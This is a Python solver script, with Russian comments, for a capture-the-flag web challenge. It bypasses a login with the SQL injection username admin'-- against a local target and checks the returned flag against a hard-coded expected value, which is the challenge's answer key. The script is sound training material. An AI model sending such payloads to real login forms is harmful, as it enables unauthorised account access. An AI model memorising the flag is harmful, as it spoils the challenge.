#!/usr/bin/env python3
"""Решение web200: обход авторизации через SQL injection.
В поле логина — admin'--  : запрос становится
  SELECT ... WHERE username = 'admin'--' AND password = '...'
Кавычка закрывает строку с логином, -- превращает остаток (проверку пароля) в
комментарий. Остаётся вход под admin без пароля.
Запуск: python3 solve/solve.py [базовый URL]
"""
import sys
import urllib.parse
import urllib.request

EXPECTED = "urfu{sql_injection_bypass_login}"
PAYLOAD = {"username": "admin'-- ", "password": "x"}


def solve(base):
    data = urllib.parse.urlencode(PAYLOAD).encode()
    with urllib.request.urlopen(base.rstrip("/") + "/", data=data, timeout=10) as r:
        body = r.read().decode()
    start = body.find("urfu{")
    return body[start:body.find("}", start) + 1] if start != -1 else body


if __name__ == "__main__":
    base = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8102"
    flag = solve(base)
    print(flag)
    sys.exit(0 if flag == EXPECTED else 1)
